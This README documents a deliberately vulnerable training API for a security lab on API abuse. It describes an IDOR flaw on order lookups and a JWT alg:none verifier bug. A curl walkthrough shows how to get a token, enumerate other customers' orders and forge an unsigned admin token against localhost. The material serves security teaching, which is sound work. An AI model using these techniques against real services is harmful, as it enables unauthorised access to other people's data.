# vulnapi — the live target for Lab 3 (API abuse)

A tiny, intentionally-vulnerable REST API that backs the API-abuse module. It
holds no real data and targets no real backend — every "flag" is a training
value. Learners exploit it directly (curl / Burp / mitmproxy) and submit the
flags they recover to MASDojo, which grades by value.

Runs at **http://localhost:8091** under `docker compose up`. In the lab, the app
and Repeater reach it as **http://api-staging.vaultbank.example**: the lab proxy
forwards that name to this service (in the mobile lab, a bare name beats
`10.0.2.2:8091` in the history and in Repeater).

## Per-learner flags

Every learner gets a lab handle (`agent-<10 hex>`) in their task brief and logs
in with it. Order data and every flag are derived from that handle and the
install's secret `INSTALL_SALT` (passed to this container alone, never the
backend's other secrets), so flags differ per learner and per install and can't
be computed from this public source. `flag_for()` mirrors each task's
`challenge/generate.py`; the tests enforce parity.

## Vulnerabilities

| Endpoint | Vulnerability | Task |
|----------|---------------|------|
| `GET /orders` | Order list, correctly scoped to the caller (the app's entry point) | 27 |
| `GET /orders/{id}` | **IDOR**: authenticated but no ownership check; another customer's order sits a few ids above yours | 27 |
| `GET /admin/ledger` | **JWT alg:none**: the verifier trusts the header `alg`; a forged unsigned `role=admin` token (as your handle) is accepted | 28 |
| `GET /admin/vault` | Capstone: same forge, final flag | 30 |
| `POST /api/v1/enroll`, `/api/v1/telemetry` | The **Pulse** API (cleartext device token), also published on host port 8090 | 26 |

## Walkthrough

```bash
H=agent-xxxxxxxxxx   # your handle, planted on the device as your customer account
# 1) get a normal-user token
TOK=$(curl -s -X POST localhost:8091/login -H 'Content-Type: application/json' \
      -d "{\"username\":\"$H\",\"password\":\"x\"}" | jq -r .access_token)

# 2) IDOR: walk the ids just above your own order until one isn't yours
curl -s localhost:8091/orders/<id> -H "Authorization: Bearer $TOK"

# 3) JWT alg:none: a normal token is refused by /admin ...
curl -s localhost:8091/admin/ledger -H "Authorization: Bearer $TOK"  # 403
#    ... forge an unsigned admin token as yourself: {"alg":"none"} . {"sub":"$H","role":"admin"} . (empty sig)
```

## Test

```bash
cd vulnapi && python -m pytest tests/   # exploits work per learner + flags match the graders
```
